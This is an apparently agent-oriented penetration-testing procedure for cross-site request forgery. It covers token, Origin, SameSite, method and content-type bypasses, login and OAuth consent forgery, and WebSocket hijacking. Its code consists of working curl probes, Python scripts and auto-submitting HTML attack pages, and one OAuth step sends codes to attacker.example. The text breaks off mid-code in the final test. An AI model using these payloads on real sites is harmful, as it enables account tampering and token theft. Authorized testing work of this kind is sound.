---
name: csrf
category: vulnerabilities
description: Executable cross-site request forgery procedure for state-changing endpoints, with exact token, Origin, SameSite, method and content-type bypass requests, a delivery decision tree, false-positive rules, the evidence bar and the platform handoff.
depends_on: [session-security]
---

# CSRF

Cross-site request forgery abuses ambient authority (cookies, HTTP auth) across origins. The
class is not "the token is missing": it is a disagreement about what proves the caller's
origin. A browser attaches cookies to requests another origin caused, and the server reads the
cookie as intent. Do not rely on CORS alone; CORS gates reads, not writes. Enforce a
non-replayable token and a strict origin check on every state change, across every method,
content type and transport.

The procedure below assumes the tester has a session and a state-changing endpoint in scope.
It produces three artifacts: the accepted forged request pair, the browser condition that
delivers it, and the state delta it caused.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Ambient cookie auth | "A cookie proves the request came from our UI" | A request from another origin carries the session cookie |
| Token absence tolerated | "The framework requires the token" | Mutation accepted with the token field deleted |
| Token presence mistaken for validation | "A field named csrf, canary or authenticity_token is checked" | Junk, empty or foreign value accepted |
| Token not bound | "The token is tied to this user, session and action" | The attacker's own token works in the victim's session |
| Predictable token | "The token is unguessable" | Hex of a timestamp, a counter, or a short token reproduced from another session |
| Double-submit without server binding | "Cookie and field must match, and an attacker cannot set cookies" | Any equal pair accepted; the cookie is injectable from a sibling origin |
| Origin/Referer not enforced | "The browser sets Origin, so the server can trust it" | Forged, absent or null Origin accepted |
| SameSite=Lax as the only control | "Lax blocks cross-site writes" | Top-level GET state change, or the implicit-Lax 2-minute POST window |
| SameSite=None | "OAuth needs None, so the token carries the defense" | None plus no token is a plain cross-site write |
| SameSite=Strict | "Strict closes the class" | A same-site hop through an open redirect or XSS re-enters the site |
| Method-based guard | "Only POST mutates state" | GET, PUT, PATCH, DELETE or a method override without the token |
| Content-type-based guard | "JSON needs a CORS preflight" | Form, multipart or text/plain body parsed by the same handler |
| Parser coercion | "The client sends JSON, so the API only accepts JSON" | text/plain body, duplicate keys or parameter-to-object coercion reaches the handler |
| WebSocket assumes SOP | "The same-origin policy protects WebSockets" | Handshake carries cookies with no Origin check; the attacker reads frames too |
| Login/logout treated as non-state | "Logging in needs the password, so login is not CSRF" | Forced logout then login CSRF binds the victim to the attacker's session |
| OAuth consent is a POST | "A POST consent form cannot be forged" | Consent accepted cross-site with a junk state and a prerequisite cookie |
| Upload and action endpoints outside the guard | "Multipart needs a form the attacker does not control" | fetch with FormData, or a text-only action field, mutates state |
| CORS mistaken for a CSRF defense | "Cross-origin writes are blocked by CORS" | Simple-request writes pass; CORS only gates reads |
| State-changing GET with feedback | "A GET is a read" | GET changes state and a third party can observe the effect |
| Deep link and WebView ambient auth | "The app is not a browser origin" | A custom scheme action executes with the app session and no token |

## Attack surface

**Session types**
- Web apps with cookie-based sessions and HTTP auth
- JSON/REST, GraphQL (GET or persisted queries), file upload endpoints

**Authentication flows**
- Login/logout, password/email change, MFA toggles

**OAuth/OIDC**
- Authorize, token, logout, disconnect/connect endpoints

## High-value targets

- Credentials and profile changes (email/password/phone)
- Payment and money movement, subscription/plan changes
- API key/secret generation, PAT rotation, SSH keys
- 2FA/TOTP enable/disable, backup codes, device trust
- OAuth connect/disconnect, logout, account deletion
- Admin/staff actions and impersonation flows
- File uploads/deletes, access control changes

## Decision tree

```
A state-changing endpoint is in scope.
|
+- Is the session material a cookie or HTTP auth?
|  +- No (bearer token in a header only) -> CSRF is not the class.
|  |     Test login CSRF and WebSocket auth separately.
|  +- Yes (cookie, Basic, client cert, hybrid)
|     |
|     +- Is a token, custom header or re-auth guard present?
|     |  +- No / cannot tell
|     |  |    -> Origin, Referer and SameSite decide delivery.
|     |  |       Go to Test 4 and Test 7.
|     |  +- Yes
|     |       -> Is it validated? Test 3.
|     |          +- Value ignored -> finding: guard present but not enforced.
|     |          +- Value checked:
|     |             +- double-submit cookie  -> Test 8; needs a cookie-injection route.
|     |             +- hidden per-session field -> binding, reuse and coverage tests.
|     |             +- custom header -> Test 6: simple content types skip the header.
|     |             +- step-up or password re-entry -> not CSRF; stop.
|     |
|     +- Cookie SameSite and browser
|     |  +- None -> direct cross-site form or fetch (Test 7).
|     |  +- Lax  -> GET state change? top-level navigation.
|     |  |           Else implicit-Lax cookie younger than 2 minutes in Chrome.
|     |  |           Else popup/top-level GET only.
|     |  +- Strict -> same-site hop (open redirect or XSS on a sibling), else stop.
|     |
|     +- Origin/Referer enforcement -> Test 4.
|        +- Missing, forged, suffixed or null accepted -> delivery works.
|        +- Enforced -> try null Origin from a sandboxed frame, about:blank, data: URL,
|           and redirect chains before declaring it closed.
|
+- What does the write reach?
   +- Data of another principal -> chain with IDOR.
   +- A privileged action -> admin or OAuth-app chain.
   +- Readable back across origins (permissive CORS) -> exfiltration chain.
   +- Durable authorization state -> highest impact shape.
   +- Nothing observable -> still CSRF if state changed; impact argument must carry it.
```

## Test 1: Capture the request, the cookie and the guard

The first task is transcription, not payloads. Pull the exact mutation out of recorded traffic,
then replay it off-platform with a cookie jar so every later variant changes one variable.

```bash
mkdir -p /tmp/csrf && cd /tmp/csrf
TARGET="https://target.example"

# The platform path: find the mutation and its response pair, then read the raw bytes.
# traffic_search(host="target.example", contains="/account/email", limit=5)
# traffic_get(id="<row id>")
# traffic_search(host="target.example", body_contains="csrf", limit=5)
```

```bash
# Off-platform replay. Replace the credentials with the controlled test accounts.
curl -sS -D headers.txt -o /dev/null -c jar.txt \
  -X POST "$TARGET/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username=victim@example.test' \
  --data-urlencode 'password=REPLACE_WITH_TEST_PASSWORD'

# The cookie flags are the defense map: SameSite, Secure, HttpOnly, prefixes, Domain.
grep -i '^set-cookie:' headers.txt

# The guard can be a hidden field, a meta tag or a custom header.
curl -sS -b jar.txt -c jar.txt "$TARGET/account" -o account.html
python3 - <<'PY'
import re
html = open('account.html', encoding='utf-8', errors='replace').read()
patterns = (
    r'name="([^"]*(?:csrf|token|authenticity)[^"]*)"[^>]*value="([^"]*)"',
    r'<meta[^>]+name="([^"]*(?:csrf|token)[^"]*)"[^>]+content="([^"]*)"',
)
for pattern in patterns:
    for name, value in re.findall(pattern, html, re.I):
        print('guard:', name, 'value_len:', len(value))
print('bearer_or_custom_header:', bool(re.search(r'authorization|xsrf|csrf-token', html, re.I)))
PY
```

```bash
# One reusable probe so every variant reports status, body size and body hash.
cat > /tmp/csrf/probe.sh <<'SH'
#!/bin/sh
# probe.sh LABEL [curl args...]
label=${1}; shift
body=$(mktemp)
code=$(curl -sS -o "$body" -w '%{http_code}' "$@")
size=$(wc -c < "$body" | tr -d ' ')
hash=$(python3 -c 'import hashlib,sys; print(hashlib.sha256(open(sys.argv[1],"rb").read()).hexdigest()[:12])' "$body")
printf '%-16s %s %7s %s\n' "$label" "$code" "$size" "$hash"
rm -f "$body"
SH

# cookie.sh JAR NAME -> value of the last matching cookie, so headers can be rebuilt.
cat > /tmp/csrf/cookie.sh <<'SH'
#!/bin/sh
python3 - "${1}" "${2}" <<'PY'
import sys
jar, name = sys.argv[1], sys.argv[2]
rows = []
for line in open(jar, errors='replace'):
    line = line.rstrip('\n')
    if not line or (line.startswith('#') and not line.startswith('#HttpOnly_')):
        continue
    fields = line.split('\t')
    if len(fields) >= 7 and fields[5] == name:
        rows.append(fields[6])
print(rows[-1] if rows else '')
PY
SH
```

```bash
TOKEN=$(curl -sS -b jar.txt -c jar.txt "$TARGET/account" | python3 -c '
import re, sys
html = sys.stdin.read()
m = re.search(r"name=\"[^\"]*(?:csrf|token|authenticity)[^\"]*\"[^>]*value=\"([^\"]*)\"", html, re.I)
print(m.group(1) if m else "")
')
echo "token length: ${#TOKEN}"
```

Record what the platform should know: endpoint, method, content type, guard location, session
cookie name and flags, and the request row id. If the session uses only a bearer header, stop:
the class does not apply to that endpoint.

## Test 2: Baseline mutation and the before/after state

A CSRF finding needs a state delta, not just a 200. Establish that the legitimate request
changes state, then use that same diff for every forged variant.

```bash
curl -sS -b jar.txt "$TARGET/account" -o before.html

# Baseline: the same request the application sends, with a valid token and origin.
sh /tmp/csrf/probe.sh baseline -b jar.txt -X POST "$TARGET/account/email" \
  -H "Origin: $TARGET" -H "Referer: $TARGET/account" \
  --data-urlencode 'email=changed@example.test' \
  --data-urlencode "csrf_token=$TOKEN"

curl -sS -b jar.txt "$TARGET/account" -o after.html
python3 - <<'PY'
import difflib
a = open('before.html', encoding='utf-8', errors='replace').read().splitlines()
b = open('after.html', encoding='utf-8', errors='replace').read().splitlines()
for line in difflib.unified_diff(a, b, 'before', 'after', lineterm=''):
    print(line[:200])
PY
```

If the baseline needs a confirmation dialog, re-auth or an email round trip, write that down:
it raises the bar for every later variant. If the endpoint returns 200 but no state change, the
endpoint is not a state-changing endpoint for this procedure.

## Test 3: Token validation (removed, junk, empty, foreign, reused)

```bash
# Log in as the attacker in a second jar and extract that session's token.
TOKEN_ATTACKER=$(curl -sS -b jar_attacker.txt "$TARGET/account" | python3 -c '
import re, sys
html = sys.stdin.read()
m = re.search(r"name=\"[^\"]*(?:csrf|token|authenticity)[^\"]*\"[^>]*value=\"([^\"]*)\"", html, re.I)
print(m.group(1) if m else "")
')

for variant in removed junk empty foreign reused; do
  case "$variant" in
    removed) extra="" ;;
    junk)    extra="csrf_token=junk" ;;
    empty)   extra="csrf_token=" ;;
    foreign) extra="csrf_token=$TOKEN_ATTACKER" ;;
    reused)  extra="csrf_token=$TOKEN" ;;
  esac
  sh /tmp/csrf/probe.sh "$variant" -b jar.txt -X POST "$TARGET/account/email" \
    -H "Origin: $TARGET" -H "Referer: $TARGET/account" \
    --data-urlencode "email=$variant@example.test" $extra
  # Read the state after each probe: a hit means this variant took effect, an empty line means
  # it was rejected and the previous state remained.
  curl -sS -b jar.txt "$TARGET/account" | grep -oE "$variant@example\.test" | head -1
done
```

Reading the result:
- Any variant that produces the same state delta as the baseline is a bypass.
- `foreign` accepted means the token is not session-bound: a stronger finding than a missing
  token, because the designer believed the control worked.
- `removed` accepted means the field is optional, which is the common case worth checking first.
- A rejected `junk` but accepted `foreign` means validation is a format check, not an identity
  check. Keep both rows in the evidence.
- A token exposed in a meta tag or a JavaScript variable is only a defense if every state-changing
  endpoint validates it; walk the endpoint list and try the same token everywhere.
- A token that is accepted after a new session is created for the same user is not session-bound
  in the way the designer believes; record the session ids, not the token values.
- Also try the wrong value in the shape the framework expects: `null`, `undefined`, `0`, an old
  token from the same session, and a token from a form on a different endpoint.

## Test 4: Origin and Referer enforcement

Server-side enforcement is testable with curl and python3. A curl acceptance is not delivery
proof by itself; Test 7 supplies the browser condition.

```bash
cat > /tmp/csrf/origin_matrix.py <<'PY'
#!/usr/bin/env python3
# origin_matrix.py TARGET COOKIE PATH BODY [TOKEN]
# BODY contains __TOKEN__ where the token belongs.
import hashlib, sys, urllib.error, urllib.request

target, cookie, path, body = sys.argv[1:5]
token = sys.argv[5] if len(sys.argv) > 5 else ""
host = target.split("://", 1)[1]
cases = {
    "control-target": {"Origin": target, "Referer": target + "/account"},
    "no-origin": {},
    "attacker": {"Origin": "https://attacker.example", "Referer": "https://attacker.example/poc"},
    "null": {"Origin": "null"},
    "suffix": {"Origin": target + ".attacker.example"},
    "userinfo": {"Origin": "https://attacker.example@" + host},
    "case": {"Origin": target.upper()},
    "cross-site-fetch": {"Origin": "https://attacker.example", "Sec-Fetch-Site": "cross-site"},
}
for label, headers in cases.items():
    req = urllib.request.Request(target + path, data=body.replace("__TOKEN__", token).encode(), method="POST")
    req.add_header("Cookie", cookie)
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        code, data = resp.status, resp.read()
    except urllib.error.HTTPError as e:
        code, data = e.code, e.read()
    print("%-16s %s %7d %s" % (label, code, len(data), hashlib.sha256(data).hexdigest()[:12]))
PY

# Use the cookie name captured in Test 1; the session cookie is not always called session.
SESSION=$(sh /tmp/csrf/cookie.sh jar.txt session)
python3 /tmp/csrf/origin_matrix.py "$TARGET" "session=$SESSION" /account/email \
  'email=origin@example.test&csrf_token=__TOKEN__' "$TOKEN"
```

Reading the result:
- `no-origin` accepted is the strongest signal: the server has no origin check at all.
- `attacker` or `suffix` accepted means the check is a substring, prefix or regex that the
  attacker controls (put the allowed host in the query, a userinfo field or a path).
- `null` accepted means a sandboxed iframe or `data:` page can deliver it.
- `case` accepted may indicate a case-insensitive comparison that normalization varies on.
- If every forged case is rejected, the check may be real; Test 7 confirms whether the browser
  can ever send the accepted shape, and Test 6 looks for a path that skips the check.
- A strict `Referrer-Policy` can strip the Referer header entirely; a server that compares
  `Referer` fails open when it is absent, so test the absent case explicitly.
- `about:blank` inherits the opener origin, while a `data:` URL and a sandboxed iframe without
  `allow-same-origin` produce `null`. Both are delivery contexts worth testing against a check
  that rejects only real cross-site origins.
- A CORS policy can let an attacker page add a custom header the server mistakes for a token;
  that belongs to `cors-misconfiguration` as much as to this class, so record both.

## Test 5: Method and override coverage

```bash
# A GET that changes state.
sh /tmp/csrf/probe.sh get -b jar.txt "$TARGET/account/email/change?email=get@example.test"

# Other verbs with the session cookie and no token.
sh /tmp/csrf/probe.sh put -b jar.txt -X PUT "$TARGET/api/account" \
  -H 'Content-Type: application/json' --data '{"email":"put@example.test"}'
sh /tmp/csrf/probe.sh patch -b jar.txt -X PATCH "$TARGET/api/account" \
  -H 'Content-Type: application/json' --data '{"email":"patch@example.test"}'
sh /tmp/csrf/probe.sh delete -b jar.txt -X DELETE "$TARGET/api/account?email=delete@example.test"

# Method override in a simple POST.
sh /tmp/csrf/probe.sh override-form -b jar.txt -X POST "$TARGET/api/account" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'email=override@example.test&_method=DELETE'
sh /tmp/csrf/probe.sh override-header -b jar.txt -X POST "$TARGET/api/account" \
  -H 'X-HTTP-Method-Override: DELETE' \
  --data 'email=override2@example.test'

# HEAD and OPTIONS rarely change state, but a framework that runs view logic on every verb can.
sh /tmp/csrf/probe.sh head -b jar.txt -I "$TARGET/account/email/change?email=head@example.test"
sh /tmp/csrf/probe.sh options -b jar.txt -X OPTIONS "$TARGET/account/email/change?email=options@example.test"
```

Read the state after each. A verb or override that reaches the same handler as the POST but
skips the token check is a bypass. The GET row also feeds the top-level navigation delivery in
Test 7: a browser can be forced to navigate to a GET.

## Test 6: Content-type switching and JSON reconstruction

```bash
sh /tmp/csrf/probe.sh form -b jar.txt -X POST "$TARGET/api/email" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'email=form@example.test'
sh /tmp/csrf/probe.sh multipart -b jar.txt -X POST "$TARGET/api/email" -F 'email=multi@example.test'
sh /tmp/csrf/probe.sh textplain-json -b jar.txt -X POST "$TARGET/api/email" \
  -H 'Content-Type: text/plain' --data '{"email":"textplain@example.test"}'
sh /tmp/csrf/probe.sh textplain-form -b jar.txt -X POST "$TARGET/api/email" \
  -H 'Content-Type: text/plain' --data 'email=textform@example.test'
sh /tmp/csrf/probe.sh duplicate -b jar.txt -X POST "$TARGET/api/email" \
  --data 'email=one@example.test&email=two@example.test'
sh /tmp/csrf/probe.sh array -b jar.txt -X POST "$TARGET/api/email" --data 'email[]=array@example.test'
sh /tmp/csrf/probe.sh nested -b jar.txt -X POST "$TARGET/api/email" \
  --data 'data[email]=nested@example.test'
```

If the JSON handler accepts form or text/plain, the preflight argument is gone. The browser-side
delivery blocks for this test:

```html
<!-- text/plain form: the browser sends a simple request, no preflight -->
<form method="POST" action="https://target.example/api/email" enctype="text/plain">
  <input name='{"email":"attacker@example.test","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

```html
<!-- fetch no-cors: text/plain is a simple content type; credentials include sends cookies -->
<script>
fetch('https://target.example/api/email', {
  method: 'POST',
  mode: 'no-cors',
  credentials: 'include',
  headers: {'Content-Type': 'text/plain'},
  body: JSON.stringify({email: 'attacker@example.test'})
});
</script>
```

```html
<!-- sendBeacon: a POST that survives navigation, useful for fire-and-forget writes -->
<script>
navigator.sendBeacon(
  'https://target.example/api/email',
  new Blob([JSON.stringify({email: 'attacker@example.test'})], {type: 'text/plain'})
);
</script>
```

Notes that decide whether these are real:
- fetch defaults to `credentials: same-origin`, so a cross-origin request sends no cookie
  without `credentials: 'include'`.
- The `text/plain` form body ends with `=` and a newline; the server must tolerate the trailing
  bytes or reject it. Test with curl first.
- Flash and SWF are gone from current browsers; do not plan an arbitrary content-type delivery
  around them.
- If the API requires `Content-Type: application/json` and rejects simple types, the next path
  is an endpoint that forwards a form body into JSON (proxy, gateway, BFF) or a parser that
  coerces `data[foo]=bar` into an object.

## Test 7: SameSite measurement and cross-site delivery

The cookie flags decide the delivery page. Start from the Set-Cookie header captured in Test 1.

```bash
grep -i '^set-cookie:' headers.txt | python3 -c '
import sys
for line in sys.stdin:
    print(line.strip()[:220])
'
# Read for: SameSite=None|Lax|Strict, Secure, HttpOnly, __Host- or __Secure-, Domain=...
```

| Cookie state | Cross-site delivery that works |
|---|---|
| `SameSite=None; Secure` | Direct cross-site form POST, fetch or beacon |
| `SameSite=Lax` | Top-level GET navigation only; a GET state change is required |
| No SameSite attribute | Chrome treats as Lax, but a cookie younger than 2 minutes is sent on a top-level cross-site POST (the Lax+POST exception); Firefox does not have that exception |
| `SameSite=Strict` | No direct delivery; need a same-site hop such as an open redirect on the target domain |
| `__Host-` or `__Secure-` prefixed cookie | Adds Secure and, for `__Host-`, no Domain; it blocks cookie tossing, not the request forgery itself |

Delivery pages. Serve them from a host you control, open them in the tester's browser with the
victim session, and record a HAR or network log:

```html
<!-- Cross-site POST: SameSite=None, or an implicit-Lax cookie under 2 minutes old in Chrome -->
<form id="poc" method="POST" action="https://target.example/account/email">
  <input name="email" value="attacker@example.test">
</form>
<script>document.getElementById('poc').submit();</script>
```

```html
<!-- Top-level GET: the only cross-site navigation that carries SameSite=Lax cookies -->
<script>location = 'https://target.example/account/email/change?email=attacker@example.test';</script>
```

```html
<!-- Image subresource: only works when the cookie is SameSite=None; Lax blocks subresources -->
<img src="https://target.example/account/email/change?email=attacker@example.test">
```

```html
<!-- Popup: a second top-level navigation; postMessage only coordinates the flow -->
<script>
const w = window.open('https://target.example/account/email/change?email=attacker@example.test');
setTimeout(function () { try { w.postMessage('done', 'https://target.example'); } catch (e) {} }, 1500);
</script>
```

```html
<!-- SameSite=Strict: a same-site hop is required; this needs an open redirect on the target -->
<script>
location = 'https://target.example/redirect?next=/account/email/change%3Femail=attacker@example.test';
</script>
```

For multi-step actions, iframe chaining only works when the cookie is `SameSite=None`; iframes
are subresources, not top-level navigations:

```html
<iframe name="step1" src="https://target.example/step1"></iframe>
<script>
setTimeout(function () { document.getElementById('step2').src = 'https://target.example/step2'; }, 2000);
</script>
<iframe id="step2"></iframe>
```

```bash
# Serve the page and capture the browser side of the proof.
cd /tmp/csrf && python3 -m http.server 8000 --bind 127.0.0.1
# Open http://127.0.0.1:8000/poc.html in the tester browser with the victim session.
# Record the network log or a HAR, then import it into recorded traffic so the request pair
# is byte-accurate evidence:
# browser_session(action="har", lease_id=<lease>, har="<HAR JSON>")
# The imported rows are then found with traffic_search like any captured traffic.
```

The Lax+POST window is measured from cookie creation, not from page load: a session cookie set
by a login or OAuth callback is usable for a top-level cross-site POST for about 120 seconds in
Chrome, and the window is already part running when the victim lands. Test it immediately after
a fresh login; do not wait.

A browser too old to implement SameSite sends the cookie cross-site regardless of the default;
only relevant when the program supports those clients, and it must be named as the browser
condition rather than assumed.

If the cookie is `SameSite=Strict`, stop unless a same-site hop exists. If it is Lax and there is
no GET state change and no implicit-Lax cookie, stop: this endpoint is not CSRFable from a
cross-site page in current browsers.

## Test 8: Double-submit cookie and cookie scope

Double-submit (double submit) means the server compares a cookie value to a body or header value,
with no server-side binding. Two questions decide it: does the comparison exist, and can the attacker
set the cookie?

```bash
SESSION=$(sh /tmp/csrf/cookie.sh jar.txt session)

# Mismatched cookie and field: if this is rejected, a comparison exists.
sh /tmp/csrf/probe.sh mismatch -H "Cookie: session=$SESSION; csrf=AAA" \
  -X POST "$TARGET/account/email" \
  -H "Origin: $TARGET" \
  --data 'email=mismatch@example.test&csrf_token=BBB'

# Matched arbitrary pair: if this is accepted, the server only compares the two values.
sh /tmp/csrf/probe.sh matched -H "Cookie: session=$SESSION; csrf=AAA" \
  -X POST "$TARGET/account/email" \
  -H "Origin: $TARGET" \
  --data 'email=matched@example.test&csrf_token=AAA'
```

If `matched` is accepted, the remaining question is cookie injection. Check the session cookie
scope first:

```bash
grep -i '^set-cookie:' headers.txt
# A parent-domain session cookie (Domain=.target.example) with no __Host- prefix is in reach of
# any sibling subdomain. The csrf cookie must also be settable: no __Host- prefix.
```

The injection page, served from a subdomain the attacker influences (takeover, customer
subdomain, XSS, shared hosting):

```html
<!-- sibling origin: set a parent-domain csrf cookie, then submit the matching field -->
<script>
document.cookie = 'csrf=AAA; domain=.target.example; path=/; secure; samesite=none';
const f = document.createElement('form');
f.method = 'POST';
f.action = 'https://target.example/account/email';
f.innerHTML = '<input name="email" value="attacker@example.test">' +
              '<input name="csrf_token" value="AAA">';
document.body.appendChild(f);
f.submit();
</script>
```

The cookie can also be set by a CRLF response-splitting primitive on the same origin, which
`crlf-injection` owns. Without a sibling, XSS or CRLF injection route, double-submit matching is a
hardening gap, not a demonstrated bypass: report it as such, or chain the cookie injection (hand
off to `cookie-tossing` and `session-security` for the injection primitive). The same chain covers
Self-XSS on a sibling origin, which is enough to toss the cookie even when the XSS cannot
execute on the target origin itself.

## Test 9: Login and logout CSRF

```bash
# Forced logout: if it clears the CSRF token state, the victim reissues one on next load.
curl -sS -b jar.txt -c jar.txt -o /dev/null -w 'logout %{http_code}\n' "$TARGET/logout"

# Login CSRF: submit the attacker's credentials into the victim's jar.
curl -sS -b jar.txt -c jar.txt -D login_headers.txt -o /dev/null \
  -X POST "$TARGET/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username=attacker@example.test' \
  --data-urlencode 'password=ATTACKER_TEST_PASSWORD'

# Whose account is this jar now?
curl -sS -b jar.txt "$TARGET/account" | grep -oE 'attacker@example\.test|victim@example\.test' | head -3
grep -i '^set-cookie:' login_headers.txt | head -3
```

The victim-side page is an auto-submitting login form with the attacker's credentials. The
impact path: the victim continues working in the attacker's account and enters data (address,
card, documents) the attacker can read later. Prove the account swap, state the follow-on data
exposure precisely, and do not claim account takeover of the victim.

## Test 10: OAuth consent and authorize CSRF

The consent decision is a state change with a token-like parameter and a prerequisite cookie.
Load the authorize page first, then forge the consent.

```bash
# 1. Load the authorize page: this sets the prerequisite session or consent cookie.
curl -sS -c oauth_jar.txt -b oauth_jar.txt -o authorize.html \
  "$TARGET/oauth/authorize?client_id=APP_ID&redirect_uri=$TARGET/callback&scope=openid+offline_access&state=STATE"

python3 - <<'PY'
import re
html = open('authorize.html', encoding='utf-8', errors='replace').read()
for name, value in re.findall(r'<input[^>]+name="([^"]+)"[^>]*value="([^"]*)"', html, re.I):
    print('field:', name, 'len:', len(value))
PY

# 2. Forge the consent POST with junk state and junk anti-CSRF value.
curl -sS -b oauth_jar.txt -D consent_headers.txt -o consent_body.html \
  -X POST "$TARGET/oauth/consent" \
  --data-urlencode 'client_id=APP_ID' \
  --data-urlencode 'redirect_uri=https://attacker.example/cb' \
  --data-urlencode 'scope=openid offline_access' \
  --data-urlencode 'state=junk' \
  --data-urlencode 'canary=hacks_go_here'

grep -iE '^(HTTP/|location:)' consent_headers.txt
```

Read the Location header: a redirect to the attacker's `redirect_uri` with a code or token, or
an API response granting scopes, proves the consent was forged. Replace `canary` with the real
hidden parameter name found in step 1 and junk that value; a parameter that looks like a token
but is not validated is the mechanism. The prerequisite cookie is the part that makes a POST-only
CSRF viable, so confirm it exists before claiming the flow.

## Test 11: GraphQL and JSON API delivery

```bash
sh /tmp/csrf/probe.sh gql-get -b jar.txt -G "$TARGET/graphql" \
  --data-urlencode 'query=mutation { updateProfile(input:{displayName:"csrf-marker"}) { ok } }'

sh /tmp/csrf/probe.sh gql-textplain -b jar.txt -X POST "$TARGET/graphql" \
  -H 'Content-Type: text/plain' \
  --data '{"query":"mutation { updateProfile(input:{displayName:\"csrf-marker\"}) { ok } }"}'

sh /tmp/csrf/probe.sh gql-batch-plain -b jar.txt -X POST "$TARGET/graphql" \
  -H 'Content-Type: text/plain' \
  --data '[{"query":"query { me { id } }"},{"query":"mutation { updateProfile(input:{displayName:\"csrf-marker\"}) { ok } }"}]'

sh /tmp/csrf/probe.sh gql-persisted -b jar.txt -G "$TARGET/graphql" \
  --data-urlencode 'extensions={"persistedQuery":{"version":1,"sha256Hash":"<hash>"}}'
```

A GET mutation or a text/plain body is a preflightless delivery. A batched op list with a query
first can hide a mutation in a nominally safe request. Persisted queries need the hash of a
mutation the server knows; harvest hashes from the JS bundle (hand off to `js-analysis`) before
testing. Read state after each accepted variant.

## Test 12: WebSocket CSRF

Browsers attach cookies to the WebSocket handshake and do not apply the same-origin policy to
the frames. If the server does not check Origin, a cross-site page gets an authenticated
two-way channel.

```bash
cat > /tmp/csrf/ws_csrf.py <<'PY'
#!/usr/bin/env python3
# ws_csrf.py HOST PORT PATH COOKIE ORIGIN MESSAGE
# ORIGIN '-' omits the Origin header. MESSAGE is the app's first frame (a benign action).
import base64, os, socket, ssl, struct, sys

host, port, path, cookie, origin, message = sys.argv[1:7]
port = int(port)
key = base64.b64encode(os.urandom(16)).decode()
origin_line = "" if origin == "-" else "Origin: " + origin + "\r\n"
handshake = (
    "GET " + path + " HTTP/1.1\r\n"
    "Host: " + host + "\r\n"
    "Upgrade: websocket\r\n"
    "Connection: Upgrade\r\n"
    "Sec-WebSocket-Key: " + key + "\r\n"
    "Sec-WebSocket-Version: 13\r\n"
    + origin_line +
    "Cookie: " + cookie + "\r\n\r\n"
)
raw = socket.create_connection((host, port), timeout=10)
if port == 443:
    raw = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
raw.sendall(handshake.encode())
head = b""
while b"\r\n\r\n" not in head:
    chunk = raw.recv(4096)
    if not chunk:
        break
    head += chunk
status = head.split(b"\r\n")[0].decode("latin-1")
print("handshake:", status)
if " 101 " not in status:
    sys.exit(0)
payload = message.encode()
mask = os.urandom(4)
frame = bytes([0x81])
if len(payload) < 126:
    frame += bytes([0x80 | len(payload)])
else:
    frame += bytes([0x80 | 126]) + struct.pack(">H", len(payload))
frame += mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
raw.sendall(frame)
first = raw.recv(2)
if len(first) == 2:
    length = first[1] & 0x7f
    if length == 126:
        length = struct.unpack(">H", raw.recv(2))[0]
    elif length == 127:
        length = struct.unpack(">Q", raw.recv(8))[0]
    print("frame:", raw.recv(length).decode("utf-8", "replace")[:500])
PY

python3 /tmp/csrf/ws_csrf.py target.example 443 /socket "session=$SESSION" \
  "https://attacker.example" '{"action":"ping"}'
```

Run the matrix: `Origin: https://target.example` (control), `Origin: https://attacker.example`,
`Origin: null`, and `-` (absent). A 101 with a foreign or absent Origin means the handshake is
not origin-checked. Then send the application's first action frame and read the response: for
CSWSH the impact requires reading, not only sending. Test in Chrome/Edge and in Firefox, because
SameSite and cookie partitioning differ, and report per browser.

## Test 13: File upload and destructive action endpoints

Multipart is a simple request type. The browser can build one from JavaScript with a file part,
so a missing token on an upload endpoint is reachable.

```bash
printf 'csrf-upload-marker' > /tmp/csrf/probe.txt
sh /tmp/csrf/probe.sh upload -b jar.txt -X POST "$TARGET/api/avatar" \
  -F 'file=@/tmp/csrf/probe.txt;type=text/plain' -F 'name=probe'
sh /tmp/csrf/probe.sh avatar-delete -b jar.txt -X POST "$TARGET/api/avatar/delete" \
  --data 'id=1'
```

```html
<!-- cross-site multipart upload: fetch with FormData needs no preflight -->
<script>
const fd = new FormData();
fd.append('file', new Blob(['csrf-upload-marker'], {type: 'text/plain'}), 'probe.txt');
fetch('https://target.example/api/avatar', {
  method: 'POST', mode: 'no-cors', credentials: 'include', body: fd
});
</script>
```

Verify the file exists by reading the victim's profile or the storage URL with the victim
session; an upload that leaves no observable state is not a finding until you show the file.

## Test 14: CORS profile and the read half

CORS is not a CSRF defense: writes are simple requests, CORS gates whether the response can be
read. Test it because a permissive read policy turns a blind CSRF into data exfiltration and
gives the impact argument a second half.

```bash
curl -sS -D - -o /dev/null "$TARGET/api/me" -H 'Origin: https://attacker.example' \
  | grep -i '^access-control'
curl -sS -D - -o /dev/null -X OPTIONS "$TARGET/api/me" \
  -H 'Origin: https://attacker.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type' \
  | grep -iE '^(HTTP/|access-control)'
curl -sS -D - -o /dev/null "$TARGET/avatar/current" -H 'Origin: https://attacker.example' \
  | grep -i '^access-control'
```

Read the result: `Access-Control-Allow-Origin: *` without credentials is public-read;
`Access-Control-Allow-Origin: https://attacker.example` plus
`Access-Control-Allow-Credentials: true` is a credentialed read and belongs to
`cors-misconfiguration` for the full probe set. Media endpoints that echo the origin are the
cookie-authed image case: the attacker page can load the image and read pixels through a canvas,
or record a video fed from a cookie-authed stream, for silent PII extraction. Without CORS the
canvas is tainted and the read fails; the write still counts as CSRF.

## Test 15: Token quality

```bash
for i in 1 2 3 4 5; do
  curl -sS -b jar.txt "$TARGET/account" \
    | grep -oE 'name="[^"]*(csrf|token)[^"]*"[^>]*value="[^"]*"' | head -1
done | python3 -c '
import re, sys, time
tokens = []
for line in sys.stdin:
    m = re.search(r"value=\"([^\"]*)\"", line)
    if m:
        tokens.append(m.group(1))
print("samples:", len(tokens), "lengths:", sorted({len(t) for t in tokens}))
for t in tokens:
    try:
        delta = int(t, 16) - int(time.time())
        print(t[:12], "hex integer delta from now:", delta)
    except ValueError:
